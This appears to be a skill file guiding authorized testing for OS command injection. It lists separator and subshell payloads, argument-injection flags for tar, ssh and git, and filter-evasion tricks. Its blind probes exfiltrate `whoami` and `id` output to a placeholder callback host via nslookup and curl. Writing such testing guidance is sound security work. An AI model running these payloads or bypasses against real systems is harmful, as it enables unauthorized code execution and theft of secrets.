---
name: command_injection
description: OS command injection testing covering shell metacharacters, argument injection, blind/time-based detection, and bypasses
---

# Command Injection

OS command injection occurs when user input reaches a shell or process executor without strict separation of command and data. It ranges from direct concatenation into `system()` to subtle argument injection where a single flag flips a safe binary into a file write or code exec primitive. Prioritize a safe OAST oracle, then escalate carefully.

## Attack Surface

**Scope**
- Features that shell out: pings/traceroute, DNS lookups, image/PDF conversion, archive handling, backups, git operations, antivirus scans
- Filenames, metadata (EXIF), and upload paths passed to CLI tools
- Template/report generators invoking `wkhtmltopdf`, `imagemagick`, `ffmpeg`, `pandoc`
- Webhooks, integrations, and "run script" admin features

**Common Sink Functions**
- C/PHP: `system`, `exec`, `popen`, `shell_exec`, `passthru`, `proc_open`, backticks
- Python: `os.system`, `os.popen`, `subprocess.*(shell=True)`, `commands`
- Node: `child_process.exec`, `execSync` (vs safer `execFile`/`spawn` w/o shell)
- Java: `Runtime.exec`, `ProcessBuilder` with a shell wrapper
- Ruby: backticks, `system`, `%x[]`, `open("|cmd")`

## Key Vulnerabilities

### Direct Injection (shell metacharacters)

- Separators: `;`, `&&`, `||`, `|`, newline `%0a`, `&`
- Subshells: `` `cmd` ``, `$(cmd)`, `${IFS}` for space-less payloads
- Examples: `127.0.0.1; id`, `127.0.0.1 && id`, `127.0.0.1 | id`, `$(id)`

### Blind / Time-Based

- No output reflected; confirm via timing or OAST
- Timing: `; sleep 10`, `& ping -c 10 127.0.0.1 &`, `` `sleep 10` ``
- OAST: `; nslookup $(whoami).oast.example`, `| curl http://oast.example/$(id|base64)`

### Argument Injection

- Input becomes a CLI argument, not the command; inject extra flags
- `tar` `--checkpoint-action=exec=...`, `--use-compress-program`
- `curl` `-o`/`--output` to write files, `-K` config file include
- `ssh`/`scp` `-o ProxyCommand=...`, `git` `--upload-pack`/`-c core.sshCommand`
- `find` `-exec`, `zip` `--unzip-command`, `wget` `--use-askpass`
- Leading `-` in filenames/values to smuggle options

### Wildcard / Filename Injection

- Files named `--flag` or `-rf` consumed by globbed commands (`tar *`, `chown *`)
- Path traversal in filenames passed to shell tools

## Bypass Techniques

**Filtered characters**
- Spaces: `${IFS}`, `$IFS$9`, `{cmd,arg}`, `<` redirection
- Blocked keywords: variable splitting `who""ami`, `w\ho\ami`, `$@`, globbing `/bin/c?t`, `/???/c?t`
- Encoding: hex/base64 piped to a decoder then shell, `$(printf '\x69\x64')`
- Quote breaking: balance/escape existing quotes in the wrapped command

**WAF/Filter evasion**
- Newline injection (`%0a`, `%0d`) where only `;`/`&` are filtered
- Case and concatenation tricks; environment expansion (`$PATH`)
- Comment terminators to discard trailing original arguments (`#`)

## Testing Methodology

1. **Map sinks** - Any feature that processes a host, filename, URL, or document is a candidate
2. **Establish OAST** - DNS/HTTP callback as the primary, low-risk oracle
3. **Direct probes** - Append separators and subshells; observe output/echo
4. **Blind probes** - Time delays and OAST when no output is reflected
5. **Argument-injection** - When metacharacters fail, test leading `-` flags for the specific binary
6. **Wildcard cases** - Upload/create files whose names mimic flags
7. **Bypass iteration** - Apply space/keyword/encoding evasions against filters

## Validation

1. Prove server-side execution via OAST interaction attributable to the server
2. Show controlled, benign output (e.g., `id`, `uname -a`) tied to the injected input
3. For blind cases, demonstrate consistent, parameter-controlled timing deltas
4. Document the exact payload, encoding, and which binary/flag was abused (for argument injection)

## False Positives

- Input passed to `execFile`/`spawn` without a shell and without attacker-controlled flags
- Reflected metacharacters that are escaped/quoted and never reach a shell
- Timing variance from network jitter rather than an injected `sleep` (require repeatability)
- OAST callbacks from the client/browser, not the backend

## Impact

- Remote code execution, full server compromise, and pivot into internal networks
- Credential and secret theft from environment and disk
- Data destruction via injected destructive commands (avoid demonstrating these)

## Pro Tips

1. Lead with OAST and `sleep`; they detect blind cases without risky output
2. When `;`/`&&` are blocked, test newline (`%0a`) and pure argument injection
3. `${IFS}` and brace expansion defeat space filters reliably
4. Identify the exact binary (error messages, behavior) to choose argument-injection flags
5. Filenames are an underrated sink: EXIF, upload names, and globbed `*` arguments
6. Chain to a stable, minimal proof and stop; never run destructive commands
7. In white-box, grep for `shell=True`, `exec(`, backticks, and `ProcessBuilder` shell wrappers

## Summary

Whenever user data crosses into a shell or process invocation, an attacker can append commands or smuggle flags. Use parameterized process execution with argument arrays and no shell, and validate that filenames and metadata never reach a command line unescaped.
